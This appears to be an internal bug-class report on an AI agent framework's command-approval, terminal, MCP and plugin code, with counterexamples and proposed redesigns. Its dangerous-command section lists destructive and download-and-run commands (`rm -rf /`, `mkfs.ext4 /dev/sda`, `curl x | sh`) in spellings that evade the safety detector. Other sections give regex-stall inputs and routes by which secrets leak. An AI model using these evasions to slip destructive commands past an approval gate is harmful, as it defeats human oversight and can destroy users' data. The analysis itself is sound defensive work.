# Bug classes: tools-skills-terminal

Slice: `git log -i -E --grep='^fix\((tools?|skills?|mcp|terminal|approval|security|browser|plugins?|file|patch|process|docker-backend|ssh|session-rules|vault|tool-search|docker)\)'` in `/home/dev/workspaces/_refs/hermes-baseline` = 3,490 commits (2026-02 .. 2026-12; 70% after 2026-09). By scope: plugins 556, mcp 511, tools 459, approval 346, skills 341, browser 250, security 243, terminal 237, vault 99, process 68, ssh 26, patch 22. Subjects saved at `/home/dev/workspaces/_refs/tmp/tst/subjects.txt`. "Recurrence" counts below are keyword-matched subjects inside the slice (`grep -ciE` over that file), so they are approximate. Repro scripts are in `/home/dev/workspaces/_refs/tmp/tst/`. Run them with `run.sh <script>` (baseline venv, py3.14, fresh `HERMES_HOME`/`HERMES_RUNTIME_DIR` under `_refs/tmp/tst/`). Hypothesis is not installed in the baseline test venv, so the fuzzers are stdlib `random` loops. Each one is a seed for the Hypothesis test named below.

## TS01: Dangerous-command detector reads the command differently from the shell
- Invariant: any rewrite that does not change what bash runs (quoting a word, wrapping it in a launcher, putting it in a `case` arm, brace expansion, an ANSI-C spelling) leaves the hardline and approval verdict unchanged, in both directions. Unflagged text stays unflagged too.
- Recurrence: ~219 subjects, 2026-02-26..2026-12-10, still being fixed weekly. 7534b5be2c anchor rm hardline rules to command position; a7aa814c42 widen the command-position anchor to the whole hardline class; 1bc4f93e2c peel wrappers and scan carried commands for the hardline floor; b2a9525fe5 block wrapped hardline commands behind prlimit, flock, unbuffer, screen and tmux; 245a635b05 peel busybox applets; e711836749 decode bash ANSI-C quoting before hardline matching; 1ebc56ca39 detect shell-expanded command names; 5d3d105f60 scan heredoc command boundaries. False positives from the same root cause: d127fb2197 newlines inside quoted args are not command starts; 28db38b2ef stop hard-blocking quoted rm subtrees; 7b0ac910c5 markdown inline code; 9fb34895ba a .md file name is not the md verb.
- Root cause pattern: about 5,800 lines of regexes plus hand-written partial lexers (`approval/detection/*.py`). Each rule keeps its own idea of "command position" and its own wrapper list, so each fix teaches one rule one more shell spelling.
- Lives in: `approval/detection/patterns.py:detect_hardline_command`, `:detect_dangerous_command`, `:_iter_shell_command_starts`; `approval/detection/wrappers.py`; floor applied in `approval/gate.py:_floor_verdict` (runs even under YOLO and `approvals.mode: off`).
- Property test: Hypothesis. Generator: seed commands with a known verdict (`rm -rf /`, `mkfs.ext4 /dev/sda`, `dd of=/dev/sda`, `curl x | sh`, `git push --force`) composed with a grammar of semantics-preserving contexts (launchers from coreutils/util-linux, `case`/`if`/`for`/function bodies, `sh -c`/`bash -lc`/`env -S`, quoting splits, `$'..'`, brace expansion, here-strings, `echo .. | sh`). Assertion: `flagged(ctx(seed)) == flagged(seed)` and `hardline(ctx(seed)) == hardline(seed)`. Mirror generator for FPs: inert contexts (quoted args, comments, markdown, grep patterns) must never flag.
- Formal model candidate: no. It is a parser-equivalence problem, not a state machine.
- Counterexample in baseline: confirmed (`det2.py`). Outputs from `detect_hardline_command` (HL) and `detect_dangerous_command` (D):
  - `case x in x) mkfs.ext4 /dev/sda;; esac` gives HL=False, D=False: no floor and no prompt. `case x in x) rm -rf /;; esac` gives HL=False, so the floor is lost and only a prompt remains.
  - `chrt -i 0 mkfs.ext4 /dev/sda`, `taskset 1 ..`, `unshare ..`, `nsenter -t 1 -m ..`, `pkexec ..`, `runuser -u root -- ..`, `strace -f ..` all give HL=False, D=False. The same launchers in front of `rm -rf /` still prompt (D=True) only because that rule matches anywhere.
  - `echo 'mkfs.ext4 /dev/sda' | sh`, `sh <(echo '...')`, `source <(echo ..)` give HL=False, D=False, while the heredoc form `sh <<'EOF'` is caught.
  - `{rm,-rf,~}` (bash brace-expands it to `rm -rf $HOME`) gives HL=False, D=False.
  - `env -S 'curl http://x | sh'` gives D=False, despite many `env -S` fixes.
- Design that removes it by construction: lex once with a real POSIX/bash grammar into a command AST (simple commands, argv after expansion where static, unknown otherwise). Peel launchers from one table. Run every rule against the AST's command nodes. A dynamic command word is "unknown", and unknown is treated as dangerous.

## TS02: Detector scans are super-linear in command length
- Invariant: detection time is O(n) in the command length. A 4 KB command finishes in milliseconds and never holds the GIL for seconds.
- Recurrence: ~32 subjects, 2026-04-08..2026-11-14. 02a2b0167c bound two super-linear stalls; 6f86c73802 a blank-line run no longer pins the GIL; c7f533bc2b make the git global-option anchor linear; ea870b4d3e anchor launchctl lookaheads to prevent GIL starvation; b3621441ee bound the WMIC and launcher scans; ed6c244abe keep the Windows hardline scan linear on runs of bare CRs; a09db3ddb9 linear download-then-run match.
- Root cause pattern: lookaheads and backtracking regexes, each applied at every candidate command start, so a repeated unit multiplies the work. The budget (`parser_budget.py`) counts lexer work but not regex time.
- Lives in: `approval/detection/patterns.py:_detect_hardline_command`, `:_iter_dangerous_descriptions`; `approval/detection/parser_budget.py`.
- Property test: Hypothesis. Generator: a short unit drawn from shell metacharacters and keywords (`sudo `, `\$(}#`, `<<`, `$'`, `-o `), repeated k times. Assertion: `t(8k)/t(k) <= 10` (linear plus noise), and an absolute cap per KB.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`redos.py`, `redos2.py`):
  - `'\$(}#' * 800` (4,000 chars): `detect_hardline_command` 11.2 s (1.77 s at 2,000 chars, 0.44 s at 1,000), so time goes up about 4-6x each time the length doubles. `hardline_scan_incomplete` returns False at 2,000 chars, so the budget never trips.
  - `'sudo ' * 800`: hardline 4.2 s plus dangerous 3.5 s. The gate calls these per terminal call, and a prompt-injected command can stall a shared gateway.
- Design that removes it by construction: a single linear tokenizer (TS01's AST) and rules as predicates over tokens. Regexes are then applied only to bounded single words.

## TS03: Approval or consent prompt resolution: no answer is not a "deny", and every waiter wakes
- Invariant: each prompt ends in exactly one terminal state from {approved(scope), denied-by-user, withdrawn(cause), timed-out}, and every waiter, coalesced followers included, sees it. Only a human answer is recorded as a user denial. A session/permanent grant applies only to its own routed profile and session.
- Recurrence: ~59 subjects, 2026-04-03..2026-12-09. 2dfb795cb7 undelivered or unanswered CLI prompts are not user denials; 1e2cb57973 session teardown and interrupted leaders withdraw instead of denying; 6332216384 withdrawn gateway prompts no longer read as a user deny; a86d004f35 coalesced followers wake when the leader prompt dies; ac6be1c969 coalescing lookup and enqueue share one lock section; 2afb405337 withdraw the queue entry when no client can answer; 637d87bf36 (vault) a save-login prompt nobody answered is not the user's decline; 5f3f456784 wake blocked gateway approvals on session cleanup.
- Root cause pattern: the outcome is carried in strings and booleans (`choice`, `resolved`) across CLI, TUI, gateway, ACP and vault surfaces, each with its own wait loop. Lock sections and wakeups are added one path at a time.
- Lives in: `approval/gateway_wait.py:_await_gateway_decision`, `:_await_coalesced_leader`, `:_drop_entry`; `approval/gate.py:resolve_gateway_approval_card`, `:withdraw_gateway_approval`, `:clear_session`.
- Property test: Hypothesis `RuleBasedStateMachine`. Rules: open prompt (leader or coalescible follower), answer(choice, answerer), withdraw(cause), session teardown, interrupt, timeout tick, client attach and detach. Invariants: every opened prompt reaches exactly one terminal state; `denied-by-user` only after an `answer` rule; no waiter is still blocked after its leader is terminal; a grant is visible only under its (profile, session) key.
- Formal model candidate: yes. State: per prompt {pending, approved, denied, withdrawn, timedout}, waiter set, queue entry present, lock holder, client-attached flag.
- Counterexample in baseline: none found. Not exercised: it needs the gateway notify wiring.
- Design that removes it by construction: one `Prompt` object with an `Outcome` enum and one condition variable. Every surface awaits `prompt.outcome()`. Withdrawal and timeout are separate enum members, so no surface can map them to "deny".

## TS04: Shared state files: read-modify-write loses foreign entries or fails open on a bad read
- Invariant: a writer that updates one entry in a shared JSON/YAML state file (allowlist, hub `lock.json`/`taps.json`, `processes.json`, skill ledger, deny rules) keeps every entry it did not touch, including ones added by hand or by another process since its read. An unreadable or partial file never reads as "empty and permissive".
- Recurrence: ~58 subjects, 2026-03-07..2026-12-08. 9b06d3d081 saving the allowlist deletes entries the operator added by hand and resurrects ones they revoked; 9db604ce38 reload permanent allowlist by replacement; fc5b1b0d45 a pending always-save cannot write back a synced removal; 92fec1607b processes.json writers keep the worker handoffs they do not track; e622147e6a hub lock.json and taps.json updates are atomic and locked; 27e6375b41 a malformed ClawHub lock row no longer empties the installed map; 64ab818c88 an unreadable lock record fails closed on every write path; a7c0baec2c fail closed when approvals.deny rules cannot be read; ad3a8ccc0b decide deny rules from one config read.
- Root cause pattern: each feature hand-rolls load, mutate, dump on its own file. An in-memory cache is written back whole, and "parse failed" collapses to `{}`.
- Lives in: `approval/gate.py:save_permanent_allowlist`, `:_persist_choice`, `:_sync_permanent_from_disk`; `tools/process_registry_checkpoint.py`; `tools/skills_hub*.py` lock helpers; `terminal_backends/vercel_sandbox.py:_update_json_store`.
- Property test: Hypothesis `RuleBasedStateMachine` over two writers and an "operator" editor. Rules: writer A or B add, remove or revoke an entry; operator hand-edits the file; corrupt the file; reload. Model: a set with last-writer-wins per key. Invariant: file == model after every step; a corrupt file makes writers refuse rather than truncate.
- Formal model candidate: yes. State: file contents, each writer's cached snapshot, lock holder.
- Counterexample in baseline: suspected. Each store has its own helper; only `vercel_sandbox` uses a locked updater. Not run.
- Design that removes it by construction: one `update_store(path, fn)` primitive (lock, read, strict parse or raise, apply a per-key patch, atomic replace). Writers send patches, never whole snapshots.

## TS05: Patch writes new_string verbatim when old_string matched exactly
- Invariant: if `old_string` occurs exactly once verbatim in the file, the result is the file with that span replaced by `new_string` byte for byte. Heuristics (escape drift, reindent, Unicode preservation, CR handling) may change only a non-exact match.
- Recurrence: ~63 subjects, 2026-03-17..2026-12-07. bc26e5caa9 only auto-correct escape drift when both strings are consistent; 4f3dbdd512 reject ambiguous backslash drift; 23282cf1b1 stop patch's reindent pass from mangling mid-line anchors; 13f25e5fd9 preserve each normalized replacement's Unicode; d57a4c197c stop _strategy_exact emitting overlapping matches; b0f46378c9 absorbed whitespace never turns new_string's `C:\reports` into a CR; 78be458608 widen new_string \t/\r unescape to all match strategies (the change that created the bug below).
- Root cause pattern: repair heuristics that guess at model mis-escaping run after the match, including after an exact one. Each heuristic is narrowed again after it corrupts real code.
- Lives in: `tools/fuzzy_match.py:fuzzy_find_and_replace`, `:_run_strategy_chain`, `:_maybe_unescape_new_string`; `tools/escape_drift_autocorrect.py:maybe_correct_escape_drift`.
- Property test: Hypothesis. Generator: file text over an alphabet heavy in `\t \n \r\n \\ n t " '`, NBSP and U+2212; a unique substring as old; arbitrary new. Assertion: `out == c[:i] + new + c[j:]` whenever `strategy == "exact"`.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`fz1.py`: 53 of 20,000 random cases; `fz2.py`, realistic case): `content="def f():\n\tprint('a')\n\treturn 1\n"`, `old="\tprint('a')\n"`, `new="\tprint('a\\tb')\n"` writes `"\tprint('a<TAB>b')"` with `strategy=exact`. Any tab-indented file (Go, Makefiles, kernel C) loses literal `\t` escapes on edit. `\n` is spared only by a special case.
- Design that removes it by construction: exact match means a verbatim splice, with no post-processing. Escape repair is a separate, explicit strategy that runs only when no exact match exists, and it reports what it changed.

## TS06: Argument coercion changes a value the schema already accepts
- Invariant: coercion is the identity on values valid under the schema. It is invariant under equivalent schema spellings (`type: [A, B]` and `anyOf: [{type: A}, {type: B}]`), and the coerced value denotes exactly the input (no rounding or underflow).
- Recurrence: ~19 subjects, 2026-04-19..2026-12-07. dc9afec504 never hand on a number that rounded onto an integer; b7da5e8d78 coerce type-less anyOf/oneOf union args; 9ff21437a0 coerce stringified arrays/objects; fdf9343c51 wrap bare scalars for array-typed args; aa94883288 preserve nullable schema coercion; 62c2f5d8d2 coerce numeric tool args defensively; 8f81791172 map sanitized keys back through a $ref.
- Root cause pattern: coercion is written per schema keyword (`type` string, `type` list, `anyOf`, `nullable`), and each path has its own idea of "already valid".
- Lives in: `tools/arg_coercion.py:coerce_tool_args`, `:_coerce_value`, `:_union_branch_types`, `:_coerce_number`.
- Property test: Hypothesis. Generator: JSON Schema fragments (scalar types, type lists, anyOf, nullable, `$ref`) plus a value. Pair each schema with its desugared twin. Assertions: `validate(v, s) => coerce(v, s) == v`; `coerce(v, s) == coerce(v, twin(s))`; `Decimal(str(coerce(v))) == Decimal(v)` for numeric strings.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`coerce.py`): `_coerce_value("007", ["string","integer"])` returns `7`, while the `anyOf` spelling returns None from `_union_branch_types` (the value is left alone). `"true"` with `["string","boolean"]` returns `True`. `"1e-500"` with `number` returns `0.0`.
- Design that removes it by construction: normalize every schema once to a canonical union form at registration. Coerce only when `validate(v)` fails and exactly one branch accepts the parsed value.

## TS07: Schema sanitizer renames that dispatch cannot map back
- Invariant: for every key the provider-facing schema renamed, the handler receives the original key: `unrename(sanitize(S), args_in_sanitized_names) == args_in_original_names`. Names the server matches on (enum values, `required`, `dependentRequired`, discriminator) stay exact.
- Recurrence: ~41 subjects, 2026-04-23..2026-12-08. 7b793f7d2f rename provider-illegal property keys, reverse-map at dispatch; 8f81791172 map sanitized argument keys back through a $ref; decf8e3f26 keep an empty `required: []`; a47ece974b keep schema names and enum values exact; c7216185b5 dependentRequired and discriminator stay exact; 798cc60f4c repair schema-map keywords per-entry; 070c7cf00a keep required-only constraint fragments.
- Root cause pattern: the forward pass (`_sanitize_node`) recurses into every schema child keyword, while the reverse pass (`unrename_tool_args`) follows only `properties`, `items` and `$ref`. The two walkers drift.
- Lives in: `tools/schema_sanitizer.py:_sanitize_node`, `:_rename_property_keys`, `:unrename_tool_args`.
- Property test: Hypothesis. Generator: recursive schemas using properties, items, anyOf, oneOf, allOf, additionalProperties, patternProperties, $defs/$ref, with keys drawn from a set that includes `@type`, `$filter`, `a b`, `x/y`, 65+ chars and colliding sanitizations. Build args by walking the sanitized schema. Assertion: the round trip equals the original-key args, and sanitized sibling keys are unique.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`san.py`): property `cfg: anyOf[{object, properties:{"bad key"}}, array]`. The model sees `bad_key` and the handler receives `{'cfg': {'bad_key': 'v'}}`. The same happens under `allOf` and `additionalProperties`. MCP servers with JSON-LD style keys (`@type`) inside unions hit this.
- Design that removes it by construction: the sanitizer returns `(schema, rename_map_by_json_pointer)` from one walk, and the registry stores the map with the tool. Dispatch applies the stored map. No second walker exists.

## TS08: A live session's tools[] bytes change outside /new, /reload-mcp or compaction
- Invariant: within one session, the serialized `tools[]` is byte-identical across turns, resumes, agent-cache eviction and check_fn flips. It changes only on the explicit refresh events.
- Recurrence: ~52 subjects, 2026-04-05..2026-12-10. 7aca8caeaf keep a live session's tools[] frozen when a check_fn flips back; b9e983665c key the tools[] freeze on generation and selection, hold flips on pin restore; 9b839d815e expire the tool-definitions memo with its check_fn verdicts; 8e4366d358 freeze tools[] across agent-cache eviction; 2676f5fbc3 keep sent tool schemas stable across a live session; f16a431b5a a deactivated bridge tool keeps its slot; 3a1a588992 a one-shot resume keeps the session's pinned tool bytes; 5620dee7de a resume that drops a pinned tool stops describing it.
- Root cause pattern: `tools[]` is recomputed from process-global, TTL-cached inputs (check_fn verdicts, registry generation, config stat, MCP late registration) and then "held". Every new input is a new way to fork the cached prefix.
- Lives in: `tools/schemas.py:get_tool_definitions`, `:_tool_defs_cache_key`; `tools/mcp_tool_agent.py:refresh_agent_mcp_tools` (`preserve_prefix`); `agent/turn_context.py:643`.
- Property test: Hypothesis `RuleBasedStateMachine`. Rules: turn, check_fn flips true or false, registry generation bump, config touch, MCP server late-connect, cache eviction, resume from DB, `/reload-mcp`, compaction, `/new`. Invariant: `sha(tools_sent)` is constant between explicit refresh rules.
- Formal model candidate: yes. State: session pin (bytes, generation), global verdict cache, refresh flag.
- Counterexample in baseline: none found. Not exercised end to end.
- Design that removes it by construction: persist the serialized `tools[]` with the session at creation and send those stored bytes on every call. Recompute only on the three explicit events.

## TS09: Toolset composition: enable, disable and include are not set algebra
- Invariant: effective tools = ∪ resolve(enabled) − ∪ resolve(disabled). An explicit empty allowlist yields ∅, never "all". A tool registered into a toolset never turns that toolset on by itself, and disabling one toolset never removes tools that only another enabled toolset grants.
- Recurrence: ~35 subjects, 2026-03-14..2026-12-06. 14c58b599d a plugin tool in a core toolset no longer turns that toolset on; dc77f5c5ed stop subset toolset 'search' from stripping web_search; b4969d8e2d explicit empty toolset allowlist must fail closed, not open; 173a5c6290 disabled toolsets re-enable themselves after hermes tools; 96eae3542e a saved disabled MCP server no longer enables every other one; c5211e4cc3 explicit empty platform_toolsets merges no MCP servers; fb1ec36a4b `tools.include: []` is an explicit empty whitelist; 6ec2830115 one scoped tool no longer hides its toolset's other tools.
- Root cause pattern: None, `[]` and absent are conflated. Platform inference reverse-maps tools to toolsets, and composite and legacy aliases each have special cases.
- Lives in: `tools/toolsets.py:resolve_toolset`; `tools/schemas.py:_compute_tool_definitions`; `gateway/run_turn.py:_resolve_enabled_toolsets_for_source`; `hermes_cli` tools config save path.
- Property test: Hypothesis. Generator: a random toolset DAG (with cycles and diamonds), plugin registrations into existing toolsets, and enabled/disabled lists drawn from {None, [], subsets}. Assertion: the result equals the set-algebra model above.
- Formal model candidate: no.
- Counterexample in baseline: none found at the static resolver (`ts.py`: 49 toolsets, include monotonicity and `all` coverage hold). The config and platform layer was not exercised.
- Design that removes it by construction: parse config into `Selection(enabled: frozenset | ALL, disabled: frozenset)`, a tri-state type, then one pure function over the resolved DAG.

## TS10: SKILL.md frontmatter has many parsers that disagree
- Invariant: every consumer (loader and index, hub and guard scan, gateway slash slug, cron blueprint, publish, plugin skills) reads the same name, description and metadata from the same SKILL.md bytes. A name resolves to at most one skill on every surface.
- Recurrence: ~47 subjects, 2026-03-25..2026-12-05. d465fc5869 use frontmatter name in skills index instead of directory name; 59da8ec4ec refuse skill_view name collisions; f525ecdb9c skill_view applies cross-directory precedence instead of refusing; 340be3750d slash commands register only names that resolve uniquely; 370ebf2d35 guard slash commands against core-command and slug collisions; 291a158441 move platforms key out of folded description scalars; d218cf9118 handle null metadata; b66ab2bb7b clip index descriptions at any whitespace.
- Root cause pattern: at least 7 hand-written fence-and-parse functions with different fence regexes, YAML loaders, malformed-YAML fallbacks and name extraction (one splits lines on `name:`).
- Lives in: `agent/skill_utils.py:parse_frontmatter`; `tools/skills_hub_models.py:_parse_frontmatter`; `gateway/run.py:_skill_slug_from_frontmatter`; `cron/skill_blueprints.py:_split_frontmatter`; `hermes_cli/skills_hub.py:_read_frontmatter`; `hermes_cli/agent_plugins.py:_parse_skill_frontmatter`.
- Property test: Hypothesis differential. Generator: frontmatter docs built from YAML features (comments, block and folded scalars, nested `name:` keys, duplicate keys, CRLF, BOM, leading blank line, `----` fences, missing final newline, malformed YAML). Assertion: all parsers return equal `name`/`description`/`metadata`, or all reject.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`fm.py`). 9 of 11 inputs diverge:
  - `name: foo # the skill`: gateway slug `foo # the skill`, everyone else `foo`.
  - `description: |\n  name: evil\nname: real`: gateway `evil`, others `real`.
  - `name: >-\n  foo`: gateway `>-`.
  - Malformed YAML: the loader falls back to line-splitting (`foo`), while hub/guard, cron and publish see `{}`. The guard scans different metadata than the loader acts on.
  - Missing final newline after `---`: loader and hub get `None`, gateway and cron get `foo`.
- Design that removes it by construction: one `SkillManifest.parse(bytes)` returning a frozen dataclass or an error, used by every consumer. Resolve names once into a catalog keyed by canonical name, with collisions as explicit entries.

## TS11: Output caps cut text before redaction runs
- Invariant: no output a model or user sees (tool result, notification, log, preview) contains a contiguous fragment of a known-format secret longer than a few characters, however it was truncated.
- Recurrence: ~23 subjects (plus siblings in other scopes). 64b8e502e0 fix(redact) mask exact-registered secrets before output caps cut them; e768d80f84 fix(code-exec) redact remote output before the cap; 4d2c648145 fix(kanban) redact the booked reply before cutting it to 500 chars; b5b6050c81 fix(debug) redact support egress before truncation; 68cffd4457 redact truncated quoted secrets in browser logs; 6c7cfd6621 redact secrets in background process notifications; 0a6d366327 redact execute_code sandbox output.
- Root cause pattern: every output path orders the cap and the scrub itself. 64b8e502e0 moved only exact-registered values before the cut. Pattern-based (vendor prefix) redaction still runs after it.
- Lives in: `tools/results.py:truncate_head_tail`; `tools/terminal_tool_result.py:finalize_foreground_result` (cap at line 249, `redact_terminal_output` at line 261).
- Property test: Hypothesis. Generator: a vendor-format secret (`sk-ant-api03-…`, `ghp_…`, JWT) embedded at offset k in filler of length L > cap, for every k near the head and tail boundaries. Assertion: `max_common_substring(out, secret) < 8`.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`trunc2.py`). An 83-char `sk-ant-api03-…` key whose start falls one character before the tail boundary comes out as `k-ant-api03-Zq7x…AA`: 82 of 83 characters leak through `finalize_foreground_result`'s order. Any tail cut of 8 to 82 characters leaks, and head cuts of up to 12 characters leak.
- Design that removes it by construction: an output sink type whose only constructor is `redact(full_text)` and then `cap()`. A capped type cannot be built from unredacted text.

## TS12: Child-process credential scrub is a name blocklist that drifts from what Hermes reads
- Invariant: no spawned child (terminal, execute_code, stdio MCP, browser and voice helpers, third-party binaries) inherits a variable that Hermes itself consumes as a credential, unless that child is explicitly granted it. A scrub failure strips more, never less.
- Recurrence: ~40 subjects, 2026-03-13..2026-11-28. b32517a921 withhold every name Hermes reads a credential by from stdio children; 5c522f1f84 withhold config-declared provider key_env names; 14134a0b0e strip secret-source bootstrap tokens; f2e32ceead stop shared bash snapshot leaking HERMES_SESSION_*; c085276f1f keep secrets out of the on-disk session snapshot; df8b0c18ad a strip key exported in another case stays out of the snapshot; e076d230f4 rm secrets from browser_exec subprocess; 3ae25e0fbd scrub credentials from voice playback.
- Root cause pattern: the consumer list (SDKs reading env implicitly, pools, adapters) and the blocklist are maintained separately. MCP uses an allowlist, while terminal and other children use a blocklist.
- Lives in: `terminal_backends/local_env_policy.py:_is_provider_env_blocklisted`, `_HERMES_PROVIDER_ENV_BLOCKLIST` (line 194); `terminal_backends/local.py:_scrub_credentials`, `:hermes_subprocess_env`; `tools/mcp/transport.py:_build_safe_env`; `tools/computer_use/permissions.py:_child_env`.
- Property test: Hypothesis. Generator: env maps whose names come from the union of (a) every env name any provider SDK or Hermes code reads, extracted by a registry, not by grep, (b) case and `_N` variants, and (c) benign names. Assertion: for each spawn factory, `child ∩ consumed == ∅` unless granted, and factories fail closed when a helper raises.
- Formal model candidate: no.
- Counterexample in baseline: confirmed (`env.py`, `env2.py`). `ANTHROPIC_AUTH_TOKEN` passes both `hermes_subprocess_env()` and the terminal sanitizer. The blocklist (`local_env_policy.py:42-43`) has `ANTHROPIC_API_KEY` and `ANTHROPIC_TOKEN` but not `ANTHROPIC_AUTH_TOKEN`, which the Anthropic SDK reads from Hermes's environment (`agent/anthropic_adapter.py:477-480` says so). The MCP stdio allowlist passes none of these. Suspected: `computer_use/permissions.py:_child_env` returns the full `os.environ` if the sanitizer raises (fail-open into a third-party binary).
- Design that removes it by construction: child envs are built from an allowlist (PATH, locale, HOME plus explicit grants), as MCP already does. The credential registry is the single source both for reading credentials and for withholding them.

## TS13: Process tree teardown: survivors, wrong-group kills, PID reuse
- Invariant: after kill, timeout or Hermes exit, no descendant of a spawned command survives, including setsid'd and SIGTERM-ignoring ones and forks made during the grace window. Hermes never signals its own process group or a PID that has since been reused by a different process.
- Recurrence: ~126 subjects, 2026-03-16..2026-12-07. 63519c9a74 a foreground command dies with the Hermes process that ran it; e2e2a2fb43 kill children a SIGTERM-ignoring background shell spawns during the grace window; bbbcde8173 stop late forks escaping deadline tree cleanup; a5ce21c70f a local process group is its leader's pid, never a getpgid read-back; e234408607 never killpg the caller's own process group; 23c47371d2 (mcp) skip killpg when child shares gateway's group; 3050629bb3 re-validate PGID ownership before killing; 624580e836 / d47ec1012c / f87f958e92 (browser) verify daemon identity, key launches by launch identity not PID.
- Root cause pattern: each subsystem (terminal, MCP stdio, browser daemons, probes) has its own spawn and reap code using PIDs and PGIDs read back later.
- Lives in: `terminal_backends/process_registry_termination.py:_terminate_host_pid`, `:_live_descendants`, `:_post_kill_survivors`; MCP stdio watchdog in `tools/mcp/transport.py`; `tools/browser_supervisor.py`.
- Property test: Hypothesis `RuleBasedStateMachine` driving real processes on Linux: spawn(tree shape, setsid?, ignores SIGTERM?), fork-during-grace, kill(handle), parent-exit, PID reuse simulated by a fake proc table. Invariant: after kill plus the deadline, the live descendants of the handle are ∅; no signal goes to `getpgrp()` or to a pid whose start-time differs from the recorded one.
- Formal model candidate: yes. State: process tree, pgids, recorded (pid, start_time), signal log, deadline.
- Counterexample in baseline: suspected. The consolidated fixes are recent and per-subsystem. Not run.
- Design that removes it by construction: one spawn primitive per OS that puts every child in a kernel containment unit (cgroup or systemd scope on Linux, Job Object on Windows) and kills the unit. Handles carry (pid, start_time) and never a bare PID.

## TS14: Background process completion is published exactly once with its final output
- Invariant: each background process produces exactly one completion record, owned by its spawning session or profile. The record holds the final output and the first terminal outcome (exit or kill or lost), whichever of reader thread, poller, observer or cleanup sees it first.
- Recurrence: ~60 subjects, 2026-04-17..2026-12-07. e36a818033 a completion is published once, by its owner, with its final output; b730652c3b the first terminal result wins over a later observer's exit; 0724a6a0fd persist the kill outcome when the reader thread finalises first; 1770825481 register readers atomically with completion; b72e373e23 retain completed results across exit; 88a28d17c7 dedupe CLI completion after short-ID poll; c7a14f6acd settle a closed env's processes only when its cleanup ended them; 62bb9bc87a a refused device poll is not the process's exit.
- Root cause pattern: several concurrent observers write the outcome with no single compare-and-set owner.
- Lives in: `terminal_backends/process_registry.py:_publish_finished` (line 1158); `terminal_backends/process_registry_env_scope.py:settle_env_closed`; `terminal_backends/process_registry_output_log.py`.
- Property test: Hypothesis `RuleBasedStateMachine`. Rules: reader EOF, poller sees exit, kill request, env cleanup, notifier delivery, short-ID poll, Hermes restart from checkpoint. Invariant: publications per process is at most 1 and equals 1 after quiescence; the outcome equals the first terminal event; the owner is unchanged.
- Formal model candidate: yes. State: per process {running, exited(code), killed, lost}, published flag, owner, observers' views.
- Counterexample in baseline: none found. Not exercised.
- Design that removes it by construction: a single `Completion` cell per process with an atomic `set_once(outcome)`. Observers only call `set_once`, and the publisher subscribes to the cell.

## TS15: MCP connection lifecycle: park, revive, breaker and reconnect
- Invariant: a server that becomes reachable again is reconnected within a bounded time. A permanent failure (bad credentials, 4xx config) parks without retry storms. A call that was in flight when the transport died is never replayed twice. There is at most one live connection attempt per (profile, server).
- Recurrence: ~96 subjects, 2026-04-21..2026-12-09. 88c02469cc never permanently wedge the circuit breaker on a dead transport; e334700809 reset reconnect retry counter after success; b5ca19118e guard against duplicate spawns and stale connecting entries; e412316b81 self-probe parked servers so they can actually revive; 144b86ef48 avoid replay after mid-call stdio exit; 3e6b437762 park permanent failures immediately; f7b26efc2f a parked OAuth server no longer replays its dead refresh token; f0d79f0963 reconnect when a restarted server rejects the old session with a 400.
- Root cause pattern: the lifecycle is spread over flags (parked, cooldown, breaker strikes, retry budget, connecting entry) on a long `connection.py`, with no explicit state enum.
- Lives in: `tools/mcp/connection.py:_park`, `:_park_and_rearm`, `:_on_initial_connect_error`, `:_reconnect_or_reraise_group`, `:_wait_for_reconnect_or_shutdown`; `tools/mcp/manager.py`.
- Property test: Hypothesis `RuleBasedStateMachine` with a fake transport. Rules: connect ok/fail (transient, auth, 4xx, 400-stale-session), mid-call death, config edit, OAuth completion, `/reload-mcp`, clock advance, concurrent discovery. Invariants: liveness ("reachable ⇒ connected within T" checked after clock advances); attempts per key ≤ 1; each call executes at most once.
- Formal model candidate: yes. State: {disconnected, connecting, live, parked(reason), closed}, breaker strikes, retry budget, in-flight call ids, wake events.
- Counterexample in baseline: none found. Not exercised.
- Design that removes it by construction: an explicit state machine (enum plus transition table) owned by one task per (profile, server). Calls carry idempotency marks, and the retry layer refuses to resend a non-idempotent call.

## TS16: A plugin callback can take down the host or its siblings
- Invariant: any plugin callback (register, hook, middleware, event, RPC, async command) that raises, raises SystemExit, hangs, or returns malformed data affects only that plugin. Other plugins and the turn proceed within a bounded time, and the failure is reported once.
- Recurrence: ~45 subjects, 2026-04-30..2026-12-10. 656c1c9bda isolate SystemExit in event, middleware and prompt-section callbacks too; 9863e315f1 per-plugin load deadline so a hung register() no longer hangs startup; cdd58810a4 one worker per callback while a timed-out worker still runs; 3f80dc9a5a fail-report once, not per event; 1f6e0ddb52 snapshot sys.modules keys before evicting plugin submodules; d39883cf8c a vault plugin backend returning malformed data only breaks itself; f7bbbc474e abandon only nested loads still running at outer timeout; 447a2bba3a bound async plugin command await.
- Root cause pattern: each callback kind has its own invoke wrapper with its own exception set and timeout.
- Lives in: `hermes_cli/plugins.py:invoke_hook` (line 1155); `hermes_cli/lifecycle.py:invoke_hook`.
- Property test: Hypothesis. Generator: a set of fake plugins, each callback drawn from {ok, raise Exception, raise SystemExit, raise KeyboardInterrupt, sleep forever, return garbage, async variants}. Action: run startup and a turn. Assertion: it finishes within a bound, the ok plugins' effects are present, and there is one report per failing (plugin, hook).
- Formal model candidate: no.
- Counterexample in baseline: none found. Not run.
- Design that removes it by construction: one `call_plugin(kind, fn, deadline)` boundary (BaseException minus the host's own cancel, a deadline, schema-validated return) used by every callback kind.

## TS17: Path identity is lexical, so aliases or escapes slip through
- Invariant: two spellings that open the same file are one file for validation (V4A overlay, read tracking, guards), and no spelling resolves outside its root (skill dirs, bundles, archives).
- Recurrence: ~107 subjects, 2026-02-27..2026-12-09. 82b9c6e19d V4A ops that alias one file validate as one file; e5a263996a a trailing / or /. never shares the file's overlay key; 5b435020bd keep '..' and case distinct in overlay keys; 1722a27089 key the overlay on the path the backend opens; 0a99750128 Delete and Move act on a symlink itself; 313a8c6833 replace string prefix check with strict path containment; 6fa646e7d8 reject colon in bundle path components (NTFS ADS); c26af46811 reject symlinks in skill bundles; 1cb2311bad skill_view traversal; 3a7907b278 zip-slip.
- Root cause pattern: identity is computed from strings because the backend may be remote. Each surface invents its own normalization.
